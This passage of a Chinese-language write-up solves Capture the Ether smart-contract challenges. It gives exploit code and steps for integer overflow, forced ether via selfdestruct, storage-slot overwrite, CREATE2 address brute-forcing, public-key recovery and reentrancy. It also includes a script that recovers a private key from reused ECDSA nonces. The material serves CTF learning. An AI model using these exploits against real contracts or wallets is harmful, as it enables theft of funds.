# step3 transferFrom(address)
log.info("Step3 , call transferFrom to solve challenge")
#    function transferFrom(address from, address to, uint256 value) public {
tx = contract.functions.transferFrom(HelpAccount.address,HelpAccount.address, 500).buildTransaction(
    {
        'nonce' : w3.eth.getTransactionCount(MasterAccount.address),
        'gas' : 3000000
    }
)
signed =  MasterAccount.signTransaction(tx)
tx_id  =  w3.eth.sendRawTransaction(signed.rawTransaction)
receipt = w3.eth.wait_for_transaction_receipt(tx_id, timeout = 300)
if receipt['status'] != 1:
    log.failure("Step3 Failed !")
    exit(0)

print(contract.functions.isComplete().call())
log.success("Solved !")
```

### 3. Retirement fund

**题目描述：**

This retirement fund is what economists call a [commitment device](https://en.wikipedia.org/wiki/Commitment_device). I’m trying to make sure I hold on to 1 ether for retirement.

I’ve committed 1 ether to the contract below, and I won’t withdraw it until 10 years have passed. If I *do* withdraw early, 10% of my ether goes to the `beneficiary` (you!).

I really don’t want you to have 0.1 of my ether, so I’m resolved to leave those funds alone until 10 years from now. Good luck!

```
pragma solidity ^0.4.21;

contract RetirementFundChallenge {
    uint256 startBalance;
    address owner = msg.sender;
    address beneficiary;
    uint256 expiration = now + 10 years;

    function RetirementFundChallenge(address player) public payable {
        require(msg.value == 1 ether);

        beneficiary = player;
        startBalance = msg.value;
    }

    function isComplete() public view returns (bool) {
        return address(this).balance == 0;
    }

    function withdraw() public {
        require(msg.sender == owner);

        if (now < expiration) {
            // early withdrawal incurs a 10% penalty
            msg.sender.transfer(address(this).balance * 9 / 10);
        } else {
            msg.sender.transfer(address(this).balance);
        }
    }

    function collectPenalty() public {
        require(msg.sender == beneficiary);

        uint256 withdrawn = startBalance - address(this).balance;

        // an early withdrawal occurred
        require(withdrawn > 0);

        // penalty is what's left
        msg.sender.transfer(address(this).balance);
    }
}
```

Enjoy this inspirational music while you work: [Smooth Criminal](https://www.youtube.com/watch?v=Mx0xCI1jaUM).

**解题：**

题目设置了一个十年后才能取出 eth 的合约， 要求我们提前取出所有的 Balance 。重点在 `collectPenalty` 函数上。

如果我们能使得 `withdrawn > 0` 成立， 则可以取出所有的恶 balance , 我们会注意到 `startBalance - address(this).balance` 存在溢出， 但是条件得是 `startBalance` 小于 `address(this).balance` 。

这里涉及到一个知识点：

`SELFDESTRUCT` 函数可以强制发送 ETH：

`SELFDESTRUCT` 是一个自毁函数，当你调用它的时候，它会使该合约无效化并删除该地址的字节码，然后它会把合约里剩余的balance发送给参数所指定的地址，比较特殊的是这笔ether的发送将无视合约的fallback函数，所以它是强制性的 。

攻击合约代码：

```
pragma solidity ^0.4.21;

contract ForceAttack {

function ForceAttack(address target) public payable {
        require(msg.value > 0);
        selfdestruct(target);
    }
}
```

[![](./images/09.webp)](https://sw-blog.oss-cn-hongkong.aliyuncs.com/img/2022-05-03-56e0b6532a1b9189dca92827361b4251-6a4de7.png)

最后调用 `collectPenalty` 函数即可。

### 4. Mapping

**题目描述:**

MATH: 750 POINTS

[Begin Challenge](https://capturetheether.com/challenges/math/mapping/#)

Who needs `mapping`s? I’ve created a contract that can store key/value pairs using just an array.

```
pragma solidity ^0.4.21;

contract MappingChallenge {
    bool public isComplete;
    uint256[] map;

    function set(uint256 key, uint256 value) public {
        // Expand dynamic array as needed
        if (map.length <= key) {
            map.length = key + 1;
        }

        map[key] = value;
    }

    function get(uint256 key) public view returns (uint256) {
        return map[key];
    }
}
```

Enjoy this inspirational music while you work: [Map To My Heart](https://www.youtube.com/watch?v=A259WnFMRXI).

**解题：**

题目设置了 一个 map ， 我们可以对 map 进行操作， 要求将 `isComplete` 设置为 True 即可。 感觉就是溢出 map 的空间，覆盖到 `isComplete` 的位置即可。

通过了解，我们可以知道动态数组，其在声明中所在位置决定的存储位里存放的是其长度，而其中的变量的存储位则是基于其长度所在的存储进行，这部分的详细内容可以参见此处一篇翻译文章[了解以太坊智能合约存储](https://segmentfault.com/a/1190000013791133)

solidity的storage slot存储

```
slot 0: isComplete
slot 1: map.length
// ...
slot keccak(1): map[0]
slot keccak(1) + 1: map[1]
slot keccak(1) + 2: map[2]
slot keccak(1) + 3: map[3]
slot keccak(1) + 4: map[4]
// ...
```

动态数组内变量所在的存储位的计算公式即为

> keccak256(slot) + index

map.length = key + 1;
当map.length溢出会回绕到slot 0 即可完成isComplete的覆盖

```
>>> a = binascii.unhexlify('%064x' % 1)
>>> Web3.keccak(a)
HexBytes('0xb10e2d527612073b26eecdfd717e6a320cf44b4afac2b0732d9fcbe2b7fa0cf6')

>>> 2**256 - int(0xb10e2d527612073b26eecdfd717e6a320cf44b4afac2b0732d9fcbe2b7fa0cf6)
35707666377435648211887908874984608119992236509074197713628505308453184860938
```

则在 `35707666377435648211887908874984608119992236509074197713628505308453184860938` 位置设置为 1 即可。

[![](./images/10.webp)](https://sw-blog.oss-cn-hongkong.aliyuncs.com/img/2022-05-03-d1dcf575fc9218b0e5e3c8830d9072f1-2cf778.png)

### 5. Donation

**题目描述：**

A candidate you don’t like is accepting campaign contributions via the smart contract below.

To complete this challenge, steal the candidate’s ether.

```
pragma solidity ^0.4.21;

contract DonationChallenge {
    struct Donation {
        uint256 timestamp;
        uint256 etherAmount;
    }
    Donation[] public donations;

    address public owner;

    function DonationChallenge() public payable {
        require(msg.value == 1 ether);

        owner = msg.sender;
    }

    function isComplete() public view returns (bool) {
        return address(this).balance == 0;
    }

    function donate(uint256 etherAmount) public payable {
        // amount is in ether, but msg.value is in wei
        uint256 scale = 10**18 * 1 ether;
        require(msg.value == etherAmount / scale);

        Donation donation;
        donation.timestamp = now;
        donation.etherAmount = etherAmount;

        donations.push(donation);
    }

    function withdraw() public {
        require(msg.sender == owner);

        msg.sender.transfer(address(this).balance);
    }
}
```

Enjoy this inspirational music while you work: [Space Force](https://www.youtube.com/watch?v=_AUXpnB065o).

**解题：**

这也是一个变量覆盖题目。 Struct在函数内非显式地初始化的时候会使用storage存储而不是memory。具体讲就是 `donate()` 中 `donation` 定义时未指定引用，默认指向 slot0 。 因此我们可覆盖solt 0和slot 1处1存储的状态变量，恰好solt 1存储的即为owner

```
Donation donation;
donation.timestamp = now;
donation.etherAmount = etherAmount;

now覆盖slot(0) etherAmount覆盖slot(1) 利用etherAmount覆盖owner
```

我们需要将 owner 覆盖为我们的账户， 然后将 balance 取出。

攻击： 设置 value 满足要求，即 `address // 10**36` , 设置 etherAmount 的值为我的地址

[![](./images/11.webp)](https://sw-blog.oss-cn-hongkong.aliyuncs.com/img/2022-05-04-6f26b26a462d04d333633fe40ca5cc26-aaa1a0.png)

攻击后：

[![](./images/12.webp)](https://sw-blog.oss-cn-hongkong.aliyuncs.com/img/2022-05-04-4b66ff4cca9faf1eecd042aeeb118525-f7a3f0.png)

这样我就可以将 balance 全部取出了。

### 6. Fifty years

**题目描述：**

This contract locks away ether. The initial ether is locked away until 50 years has passed, and subsequent contributions are locked until even later.

All you have to do to complete this challenge is wait 50 years and withdraw the ether. If you’re not that patient, you’ll need to combine several techniques to hack this contract.

```
pragma solidity ^0.4.21;

contract FiftyYearsChallenge {
    struct Contribution {
        uint256 amount;
        uint256 unlockTimestamp;
    }
    Contribution[] queue;
    uint256 head;

    address owner;
    function FiftyYearsChallenge(address player) public payable {
        require(msg.value == 1 ether);

        owner = player;
        queue.push(Contribution(msg.value, now + 50 years));
    }

    function isComplete() public view returns (bool) {
        return address(this).balance == 0;
    }

    function upsert(uint256 index, uint256 timestamp) public payable {
        require(msg.sender == owner);

        if (index >= head && index < queue.length) {
            // Update existing contribution amount without updating timestamp.
            Contribution storage contribution = queue[index];
            contribution.amount += msg.value;
        } else {
            // Append a new contribution. Require that each contribution unlock
            // at least 1 day after the previous one.
            require(timestamp >= queue[queue.length - 1].unlockTimestamp + 1 days);

            contribution.amount = msg.value;
            contribution.unlockTimestamp = timestamp;
            queue.push(contribution);
        }
    }

    function withdraw(uint256 index) public {
        require(msg.sender == owner);
        require(now >= queue[index].unlockTimestamp);

        // Withdraw this and any earlier contributions.
        uint256 total = 0;
        for (uint256 i = head; i <= index; i++) {
            total += queue[i].amount;

            // Reclaim storage.
            delete queue[i];
        }

        // Move the head of the queue forward so we don't have to loop over
        // already-withdrawn contributions.
        head = index + 1;

        msg.sender.transfer(total);
    }
}
```

Enjoy this inspirational music while you work: [100 Years](https://www.youtube.com/watch?v=tR-qQcNT_fY). I guess just listen to half of it.

**解题：**

通过前面几天题，我可以知道以下暂时可以得到信息：

1. 函数里使用了storage存储来初始化一个contribution结构体， 因此我们可以覆盖 queue 的长度以及 head 的值。

   ```
      msg.value覆盖slot(0) -> queue.length
      timestamp覆盖slot(1) -> head
   ```
2. 溢出漏洞： `require(timestamp >= queue[queue.length - 1].unlockTimestamp + 1 days);`

   queue 的长度可控， 动态数组queue 的变量所在的存储位计算规则为 `keccak256(slot) + index * elementsize` , `elementsize` 即为结构体Contribution的size

利用思路：

1. 启动合约，此时 queue.length =1， head = 0
2. 调用 `upsert(1, 2**256-24*60*60)` 通过溢出绕过 `require(timestamp >= queue[queue.length - 1].unlockTimestamp + 1 days);` 检查，即 2**256 + 24 * 60 * 60 = 0；

   此时 queue.length = 1 & head = 2**256-24*60*60
3. 再调用一次 upsert(2, 0) , 调用后, queue.length = 2 & head = 0
4. 最后取出所有 balance `withdraw(2)`

step1:

[![](./images/13.webp)](https://sw-blog.oss-cn-hongkong.aliyuncs.com/img/2022-05-04-bb55f7096b52bade3eecbfba467eb62d-51245c.png)

step: 2

[![](./images/14.webp)](https://sw-blog.oss-cn-hongkong.aliyuncs.com/img/2022-05-04-bf6122e01097faa518bcbc945c25ace2-3c0763.png)

然后在执行withraw 的时候发现失败了，通过调试以及查阅资料发现：

```
contribution的amount值并不是我们传递的msg.value的值，在其基础上还加了1.开始我也不太明白，后来debug发现原来queue.length也是msg.value+1，因为二者共用一块存储，应该是queue.length增加时也修改了amount的值，至于此处queue.length为何+1，则是因为queue.push操作，因为其在最后执行增添对象的任务，添加以后它会将queue.length进行+1操作

这样一切就解释的通了，关键就是这里amount进行了+1，所以在withdraw是所统计的total事实上是大于合约所拥有的balance，所以transfer无法执行，这一点确实有点难到我了，必须想个办法抵消这一步+1的操作

很快，我意识到我可以利用value来覆盖已有的contribution，既然发1 wei会加1，那我发两次，这样得到的amount就是2，也就是我实际发送的wei数目，所以把上面那两步写入操作都改成1 wei下的操作即可 。
```

**参考资料：**

[capture the ether write up(warmup and Math) - 安全客，安全资讯平台 (anquanke.com)](https://www.anquanke.com/post/id/153375#h3-11)

## Account

### 1. Fuzzy identity

**题目描述：**

This contract can only be used by me (smarx). I don’t trust myself to remember my private key, so I’ve made it so whatever address I’m using in the future will work:

1. I always use a wallet contract that returns “smarx” if you ask its `name`.
2. Everything I write has bad code in it, so my address always includes the hex string `badc0de`.

To complete this challenge, steal my identity!

```
pragma solidity ^0.4.21;

interface IName {
    function name() external view returns (bytes32);
}

contract FuzzyIdentityChallenge {
    bool public isComplete;

    function authenticate() public {
        require(isSmarx(msg.sender));
        require(isBadCode(msg.sender));

        isComplete = true;
    }

    function isSmarx(address addr) internal view returns (bool) {
        return IName(addr).name() == bytes32("smarx");
    }

    function isBadCode(address _addr) internal pure returns (bool) {
        bytes20 addr = bytes20(_addr);
        bytes20 id = hex"000000000000000000000000000000000badc0de";
        bytes20 mask = hex"000000000000000000000000000000000fffffff";

        for (uint256 i = 0; i < 34; i++) {
            if (addr & mask == id) {
                return true;
            }
            mask <<= 4;
            id <<= 4;
        }

        return false;
    }
}
```

Enjoy this inspirational music while you work: [Research Me Obsessively](https://www.youtube.com/watch?v=8wxBLq_C2KQ).

**解题：**

题目要求：

1. `IName(addr).name() == bytes32("smarx");`
2. 地址中要存在 `badc0de`

通过查阅资料可以知道：

参考黄皮书公式(81)，部署合约时，目标地址有两种计算方式，分别为 `CREATE` 和 `CREATE2`

[![](./images/15.webp)](https://sw-blog.oss-cn-hongkong.aliyuncs.com/img/2022-05-04-aedbc263cf9014b44bfa488ac580a3a2-7b7f6a.png)

我们通过 `CREATE2` 爆破salt计算合约地址，包含badc0de即可

1. 部署攻击合约的部署合约利用create2获取包含特定字符的攻击合约地址

```
pragma solidity ^0.5.12;
contract FuzzyIdentitySolverDeployer {

    function deploy(bytes memory code, uint256 salt) public
returns(address) {

        address addr;
        assembly {

          addr := create2(0, add(code, 0x20), mload(code), salt)
          if iszero(extcodesize(addr)) {

            revert(0, 0)
          }

}

        return addr;
    }

}
```

部署上述合约并获取合约地址：

2. 编译攻击合约代码， 并获取攻击合约代码的 bytecode

```
pragma solidity ^0.4.21;

interface IFuzzyIdentityChallengeSolver {
    function authenticate() external;

}

contract FuzzyIdentityChallengeSolver {
    function name() public pure returns (bytes32) {

        return bytes32("smarx");
    }

    function attack(address _addr) public {
        IFuzzyIdentityChallengeSolver(_addr).authenticate();

}
}
```

```json
{
	"linkReferences": {},
	"object": "608060405234801561001057600080fd5b5061019a806100206000396000f30060806040526004361061004c576000357c0100000000000000000000000000000000000000000000000000000000900463ffffffff16806306fdde0314610051578063d018db3e14610084575b600080fd5b34801561005d57600080fd5b506100666100c7565b60405180826000191660001916815260200191505060405180910390f35b34801561009057600080fd5b506100c5600480360381019080803573ffffffffffffffffffffffffffffffffffffffff1690602001909291905050506100ef565b005b60007f736d617278000000000000000000000000000000000000000000000000000000905090565b8073ffffffffffffffffffffffffffffffffffffffff1663380c7a676040518163ffffffff167c0100000000000000000000000000000000000000000000000000000000028152600401600060405180830381600087803b15801561015357600080fd5b505af1158015610167573d6000803e3d6000fd5b50505050505600a165627a7a723058208dfe2548775f3de8273867b8111a10cf9a9ad2fbde6b7c8d41ececc20f7367380029",
	"opcodes": "PUSH1 0x80 PUSH1 0x40 MSTORE CALLVALUE DUP1 ISZERO PUSH2 0x10 JUMPI PUSH1 0x0 DUP1 REVERT JUMPDEST POP PUSH2 0x19A DUP1 PUSH2 0x20 PUSH1 0x0 CODECOPY PUSH1 0x0 RETURN STOP PUSH1 0x80 PUSH1 0x40 MSTORE PUSH1 0x4 CALLDATASIZE LT PUSH2 0x4C JUMPI PUSH1 0x0 CALLDATALOAD PUSH29 0x100000000000000000000000000000000000000000000000000000000 SWAP1 DIV PUSH4 0xFFFFFFFF AND DUP1 PUSH4 0x6FDDE03 EQ PUSH2 0x51 JUMPI DUP1 PUSH4 0xD018DB3E EQ PUSH2 0x84 JUMPI JUMPDEST PUSH1 0x0 DUP1 REVERT JUMPDEST CALLVALUE DUP1 ISZERO PUSH2 0x5D JUMPI PUSH1 0x0 DUP1 REVERT JUMPDEST POP PUSH2 0x66 PUSH2 0xC7 JUMP JUMPDEST PUSH1 0x40 MLOAD DUP1 DUP3 PUSH1 0x0 NOT AND PUSH1 0x0 NOT AND DUP2 MSTORE PUSH1 0x20 ADD SWAP2 POP POP PUSH1 0x40 MLOAD DUP1 SWAP2 SUB SWAP1 RETURN JUMPDEST CALLVALUE DUP1 ISZERO PUSH2 0x90 JUMPI PUSH1 0x0 DUP1 REVERT JUMPDEST POP PUSH2 0xC5 PUSH1 0x4 DUP1 CALLDATASIZE SUB DUP2 ADD SWAP1 DUP1 DUP1 CALLDATALOAD PUSH20 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFF AND SWAP1 PUSH1 0x20 ADD SWAP1 SWAP3 SWAP2 SWAP1 POP POP POP PUSH2 0xEF JUMP JUMPDEST STOP JUMPDEST PUSH1 0x0 PUSH32 0x736D617278000000000000000000000000000000000000000000000000000000 SWAP1 POP SWAP1 JUMP JUMPDEST DUP1 PUSH20 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFF AND PUSH4 0x380C7A67 PUSH1 0x40 MLOAD DUP2 PUSH4 0xFFFFFFFF AND PUSH29 0x100000000000000000000000000000000000000000000000000000000 MUL DUP2 MSTORE PUSH1 0x4 ADD PUSH1 0x0 PUSH1 0x40 MLOAD DUP1 DUP4 SUB DUP2 PUSH1 0x0 DUP8 DUP1 EXTCODESIZE ISZERO DUP1 ISZERO PUSH2 0x153 JUMPI PUSH1 0x0 DUP1 REVERT JUMPDEST POP GAS CALL ISZERO DUP1 ISZERO PUSH2 0x167 JUMPI RETURNDATASIZE PUSH1 0x0 DUP1 RETURNDATACOPY RETURNDATASIZE PUSH1 0x0 REVERT JUMPDEST POP POP POP POP POP JUMP STOP LOG1 PUSH6 0x627A7A723058 KECCAK256 DUP14 INVALID 0x25 0x48 PUSH24 0x5F3DE8273867B8111A10CF9A9AD2FBDE6B7C8D41ECECC20F PUSH20 0x6738002900000000000000000000000000000000 ",
	"sourceMap": "107:239:0:-;;;;8:9:-1;5:2;;;30:1;27;20:12;5:2;107:239:0;;;;;;;"
}
```

3. keccak256(0xff ++ deployingAddr ++ salt ++ keccak256(bytecode))[12:]计算攻击合约地址

```python
import random
import sys
from web3 import Web3
# CREATE2
# keccak256(0xff ++ deployingAddr ++ salt ++ keccak256(bytecode))[12:]
def _create2(deployer, salt_hexstr, hashed_bytecode):
    addr_hexbytes = Web3.keccak(hexstr=('ff' + deployer + salt_hexstr +
hashed_bytecode))
    addr = Web3.toHex(addr_hexbytes)[-40:]
    return addr
# expecting deployer='aabbccdd' (20 bytes -> 40 characters)
# salt = some decimal number
# bytecode = 'aabbccddeeff...' (variable length)
def create2(deployer, salt, bytecode):
    assert(len(deployer) == 40)
    assert(len(bytecode) % 2 == 0)
    salt_hexstr = hex(salt)[2:].zfill(64)
    hashed_bytecode = Web3.toHex(Web3.keccak(hexstr=bytecode))[2:]
    return _create2(deployer, salt_hexstr, hashed_bytecode)
def create2_search(deployer, predicate, bytecode):
    salt = 0
    hashed_bytecode = Web3.toHex(Web3.keccak(hexstr=bytecode))[2:]
    while True:
        salt += 1
        salt_hexstr = hex(salt)[2:].zfill(64)
        addr = _create2(deployer, salt_hexstr, hashed_bytecode)
        if salt % 1000 == 0:
            print('.', end='', flush=True)
        if predicate(addr):
            print(f"\nFound a match after {salt} attempts: {addr}")
            break
def main():
    if len(sys.argv) != 4:
        print(f"Usage: python3 {sys.argv[0]} deployer_addr <salt |predicate> bytecode")
        print()
        print(f"When passing a salt value, this script prints theaddress of the newly deployed contract based on the deployer address andbytecode hash.")
        print(f"Example: python3 {sys.argv[0]}Bf6cE3350513EfDcC0d5bd5413F1dE53D0E4f9aE 42 602a60205260206020f3")
        print()
        print(f"When passing a predicate, this script will search for a salt value such that the new address satisfies the predicate.")
        print(f"Example: python3 {sys.argv[0]}Bf6cE3350513EfDcC0d5bd5413F1dE53D0E4f9aE 'lambda addr: \"badc0de\" inaddr.lower()' 602a60205260206020f3")
        print(f"Another predicate that may be useful: 'lambda addr:addr.startswith(\"0\" * 8)' 602a60205260206020f3")
        sys.exit(0)

    deployer_addr = sys.argv[1]
    if deployer_addr.startswith('0x'):
        deployer_addr = deployer_addr[2:]
    bytecode = sys.argv[3]
    try:
        salt = int(sys.argv[2])
        print(create2(deployer_addr, salt, bytecode))
    except ValueError:
        predicate = eval(sys.argv[2])
        create2_search(deployer_addr, predicate, bytecode)
if __name__ == '__main__':
    main()
```

```
通过计算出来的合约攻击目标地址
```

[![](./images/16.webp)](https://sw-blog.oss-cn-hongkong.aliyuncs.com/img/2022-05-04-ffbd247b5cf6e84c2bda2bc3403eecd9-6e886e.png)

### 2. Public Key

**题目描述：**

Recall that an address is the last 20 bytes of the keccak-256 hash of the address’s public key.

To complete this challenge, find the public key for the `owner`‘s account.

```
pragma solidity ^0.4.21;

contract PublicKeyChallenge {
    address owner = 0x92b28647ae1f3264661f72fb2eb9625a89d88a31;
    bool public isComplete;

    function authenticate(bytes publicKey) public {
        require(address(keccak256(publicKey)) == owner);

        isComplete = true;
    }
}
```

Enjoy this inspirational music while you work: [Public Key Infrastructure](https://www.youtube.com/watch?v=Qp9JriLfH1w).

**解题：**

题目提供我们一个合约的地址，要求我们得到该地址的公钥。 这里涉及到以太坊的交易签名算法。当我们知道 r、s、v 和 hash时我们可以恢复出公钥。

R 、S、V 可以通过如下方法获得， 首先找到由这个账户发起的交易，然后通过脚本计算， 完整脚本如下：

```js
const ethers = require("ethers");
const Web3 = require('web3');
(async () => {
    // https://ropsten.etherscan.io/address/0x92b28647ae1f3264661f72fb2eb9625a89d88a31
    // https://ropsten.etherscan.io/getRawTx?tx=0xabc467bedd1d17462fcc7942d0af7874d6f8bdefee2b299c9168a216d3ff0edb
    const tx = ethers.utils.parseTransaction('0xf87080843b9aca0083015f90946b477781b0e68031109f21887e6b5afeaaeb002b808c5468616e6b732c206d616e2129a0a5522718c0f95dde27f0827f55de836342ceda594d20458523dd71a539d52ad7a05710e64311d481764b5ae8ca691b05d14054782c7d489f3511a7abf2f5078962');
    // console.log(tx.r)
    // console.log(tx.s)
    // console.log(tx.v)
      // code to recover the public key from https://ethereum.stackexchange.com/questions/78815/ethers-js-recover-public-key-from-contract-deployment-via-v-r-s-values
    const expandedSig = {
        r: tx.r,
        s: tx.s,
        v: tx.v
    };
    const signature = ethers.utils.joinSignature(expandedSig);
    const txData = {
        gasPrice: tx.gasPrice,
        gasLimit: tx.gasLimit,
        value: tx.value,
        nonce: tx.nonce,
        data: tx.data,
        chainId: tx.chainId,
        to: tx.to // you might need to include this if it's a regular txand not simply a contract deployment
    };
    const rsTx = await ethers.utils.resolveProperties(txData);
    const raw = ethers.utils.serializeTransaction(rsTx); // returns RLPencoded tx
    const msgHash = ethers.utils.keccak256(raw); // as specified byECDSA
    const msgBytes = ethers.utils.arrayify(msgHash); // create binaryhash
    const recoveredPubKey = ethers.utils.recoverPublicKey(msgBytes,signature);
    // recoveredPubKey is uncompressed, so starts with 0x04
    const compressedPubKey =
ethers.utils.arrayify(recoveredPubKey).slice(1);
    // console.log(compressedPubKey)

const answerPubKeyHex =
Buffer.from(compressedPubKey).toString('hex');
    console.log(`0x${answerPubKeyHex}`);
})();
//
0x613a8d23bd34f7e568ef4eb1f68058e77620e40079e88f705dfb258d7a06a1a0364dbe56cab53faf26137bec044efd0b07eec8703ba4a31c588d9d94c35c8db4
```

**参考链接：**

[签名与校验 :: 以太坊技术与实现 (learnblockchain.cn)](https://learnblockchain.cn/books/geth/part3/sign-and-valid.html)

### 3. Account Takeover

**题目描述：**

To complete this challenge, send a transaction from the `owner`‘s account.

```
pragma solidity ^0.4.21;

contract AccountTakeoverChallenge {
    address owner = 0x6B477781b0e68031109f21887e6B5afEAaEB002b;
    bool public isComplete;

    function authenticate() public {
        require(msg.sender == owner);

        isComplete = true;
    }
}
```

Enjoy this inspirational music while you work: [Pinky and The Brain Intro](https://www.youtube.com/watch?v=GBkT19uH2RQ).

**解题：**

题目要求我们获取账户私钥

找到该账户的所有交易，发现有两笔交易使用了同样的 r

解题脚本如下：：

```python
# -*-coding:utf-8-*-
from web3 import Web3, HTTPProvider
from pwn import log
infura_url = 'https://ropsten.infura.io/v3/[api_key]'
web3 = Web3(Web3.HTTPProvider(infura_url))

a= web3.eth.get_transaction("0x061bf0b4b5fdb64ac475795e9bc5a3978f985919ce6747ce2cfbbcaccaf51009")
log.info("r = {0}".format(a.r.hex()))
log.info("s = {0}".format(a.s.hex()))
log.info("v= {0}".format(a.v))

a= web3.eth.get_transaction("0xd79fc80e7b787802602f3317b7fe67765c14a7d40c3e0dcb266e63657f881396")
log.info("r = {0}".format(a.r.hex()))
log.info("s = {0}".format(a.s.hex()))
log.info("v= {0}".format(a.v))

r = 0x69a726edfb4b802cbf267d5fd1dabcea39d3d7b4bf62b9eeaeba387606167166
# txid:
0xd79fc80e7b787802602f3317b7fe67765c14a7d40c3e0dcb266e63657f881396
s2 = 0x7724cedeb923f374bef4e05c97426a918123cc4fec7b07903839f12517e1b3c8
z2 = 0x350f3ee8007d817fbd7349c477507f923c4682b3e69bd1df5fbb93b39beb1e04
# txid:
0x061bf0b4b5fdb64ac475795e9bc5a3978f985919ce6747ce2cfbbcaccaf51009
s1 = 0x2bbd9c2a6285c2b43e728b17bda36a81653dd5f4612a2e0aefdb48043c5108de
z1 = 0x4f6a8370a435a27724bbc163419042d71b6dcbeb61c060cc6816cda93f57860c
# prime order p
p = 0xfffffffffffffffffffffffffffffffebaaedce6af48a03bbfd25e8cd0364141
# based on Fermat's Little Theorem
# works only on prime n

def inverse_mod(a, n):
    return pow(a, n - 2, n)

k=(z1-z2)*inverse_mod(s1-s2,p)%p               #derivekfors1-s2
pk = (s1 * k - z1) * inverse_mod(r, p) % p     # derive private key
pkNeg=(-s1*(-k%p)-z1)*inverse_mod(r,p)%p       #-k(modp)of s1 - s2 == -s1 + s2, check -s1
log.info('k           = {:x}'.format(k))
log.info('k negation  = {:x}'.format(-k % p))

if pk == pkNeg:  # should not be false
    log.success('private key = {:x}'.format(pk))

k=(z1-z2)*inverse_mod(s1+s2,p)%p #derivekfors1+s2
pk = (s1 * k - z1) * inverse_mod(r, p) % p # derive private key pkNeg=(-s1*(-k%p)-z1)*inverse_mod(r,p)%p #-k(modp)of s1 + s2 == -s1 - s2, double check -s1
log.info('k           = {:x}'.format(k))
log.info('k negation  = {:x}'.format(-k % p))

if pk == pkNeg:  # should not be false
    log.success('private key = {:x}'.format(pk))

from eth_account import Account
acct =Account.from_key("614f5e36cd55ddab0947d1723693fef5456e5bee24738ba90bd33c0c6e68e269")
log.info('account addr {:x}'.format(acct.address))
```

然后用这个账户调用 `authenticate` 函数即可：

**参考链接：**

[Smart Contract Exploits Part 3 — Featuring Capture the Ether (Accounts) | by Enigmatic | Coinmonks | Medium](https://medium.com/coinmonks/smart-contract-exploits-part-3-featuring-capture-the-ether-accounts-c86d7e9a1400)

## Miscellaneous

### 1. Assume ownership

**题目描述：**

To complete this challenge, become the `owner`.

```
pragma solidity ^0.4.21;

contract AssumeOwnershipChallenge {
    address owner;
    bool public isComplete;

    function AssumeOwmershipChallenge() public {
        owner = msg.sender;
    }

    function authenticate() public {
        require(msg.sender == owner);

        isComplete = true;
    }
}
```

Enjoy this inspirational music while you work: [Owner Of A Lonely Heart](https://www.youtube.com/watch?v=ytc4_JJWqMQ).

**解题：**

构造函数存在拼写错误 , 导致合约部署的时候这个函数没有运行。

```
AssumeOwnershipChallenge
AssumeOwmershipChallenge
```

因此我们可以直接调用 `AssumeOwmershipChallenge` 函数设置 owner

### 2. Token bank

**题目描述：**

I created a token bank. It allows anyone to deposit tokens by transferring them to the bank and then to withdraw those tokens later. It uses [ERC 223](https://github.com/ethereum/EIPs/issues/223) to accept the incoming tokens.

The bank deploys a token called “Simple ERC223 Token” and assigns half the tokens to me and half to you. You win this challenge if you can empty the bank.

```
pragma solidity ^0.4.21;

interface ITokenReceiver {
    function tokenFallback(address from, uint256 value, bytes data) external;
}

contract SimpleERC223Token {
    // Track how many tokens are owned by each address.
    mapping (address => uint256) public balanceOf;

    string public name = "Simple ERC223 Token";
    string public symbol = "SET";
    uint8 public decimals = 18;

    uint256 public totalSupply = 1000000 * (uint256(10) ** decimals);

    event Transfer(address indexed from, address indexed to, uint256 value);

    function SimpleERC223Token() public {
        balanceOf[msg.sender] = totalSupply;
        emit Transfer(address(0), msg.sender, totalSupply);
    }

    function isContract(address _addr) private view returns (bool is_contract) {
        uint length;
        assembly {
            //retrieve the size of the code on target address, this needs assembly
            length := extcodesize(_addr)
        }
        return length > 0;
    }

    function transfer(address to, uint256 value) public returns (bool success) {
        bytes memory empty;
        return transfer(to, value, empty);
    }

    function transfer(address to, uint256 value, bytes data) public returns (bool) {
        require(balanceOf[msg.sender] >= value);

        balanceOf[msg.sender] -= value;
        balanceOf[to] += value;
        emit Transfer(msg.sender, to, value);

        if (isContract(to)) {
            ITokenReceiver(to).tokenFallback(msg.sender, value, data);
        }
        return true;
    }

    event Approval(address indexed owner, address indexed spender, uint256 value);

    mapping(address => mapping(address => uint256)) public allowance;

    function approve(address spender, uint256 value)
        public
        returns (bool success)
    {
        allowance[msg.sender][spender] = value;
        emit Approval(msg.sender, spender, value);
        return true;
    }

    function transferFrom(address from, address to, uint256 value)
        public
        returns (bool success)
    {
        require(value <= balanceOf[from]);
        require(value <= allowance[from][msg.sender]);

        balanceOf[from] -= value;
        balanceOf[to] += value;
        allowance[from][msg.sender] -= value;
        emit Transfer(from, to, value);
        return true;
    }
}

contract TokenBankChallenge {
    SimpleERC223Token public token;
    mapping(address => uint256) public balanceOf;

    function TokenBankChallenge(address player) public {
        token = new SimpleERC223Token();

        // Divide up the 1,000,000 tokens, which are all initially assigned to
        // the token contract's creator (this contract).
        balanceOf[msg.sender] = 500000 * 10**18;  // half for me
        balanceOf[player] = 500000 * 10**18;      // half for you
    }

    function isComplete() public view returns (bool) {
        return token.balanceOf(this) == 0;
    }

    function tokenFallback(address from, uint256 value, bytes) public {
        require(msg.sender == address(token));
        require(balanceOf[from] + value >= balanceOf[from]);

        balanceOf[from] += value;
    }

    function withdraw(uint256 amount) public {
        require(balanceOf[msg.sender] >= amount);

        require(token.transfer(msg.sender, amount));
        balanceOf[msg.sender] -= amount;
    }
}
```

Enjoy this inspirational music while you work: [A British Bank](https://www.youtube.com/watch?v=WDbOK_fDu9Y).

**解题：**

题目要求我们将 Bank 的余额清零。

`TokenBankChallenge.withdraw(uint256)` 中存在重入漏洞：

它先发出消息调用 `token.transfer(msg.sender)` 后修改状态

前者又会发起外部调用 `ITokenReceiver(to).tokenFallback()`，

```
if (isContract(to)) {
    ITokenReceiver(to).tokenFallback(msg.sender, value, data);
}
```

判断了to地址是否是个合约地址，如果是合约的话就用`ITokenReceiver`接口来调用`to`合约的`tokenFallback`函数，在银行合约里这个函数用更改目标的balance，但是`to`是我们可控的 ， 我们只需部署攻击合约，且该合约也存在 `tokenFallback` 函数，然后函数中再调用 `TokenBankChallenge.withdraw` , 就可以合约身份执行`withdraw`函数

步骤：

1. 部署攻击合约

```
pragma solidity ^0.4.21;

interface ITokenBankChallenge {
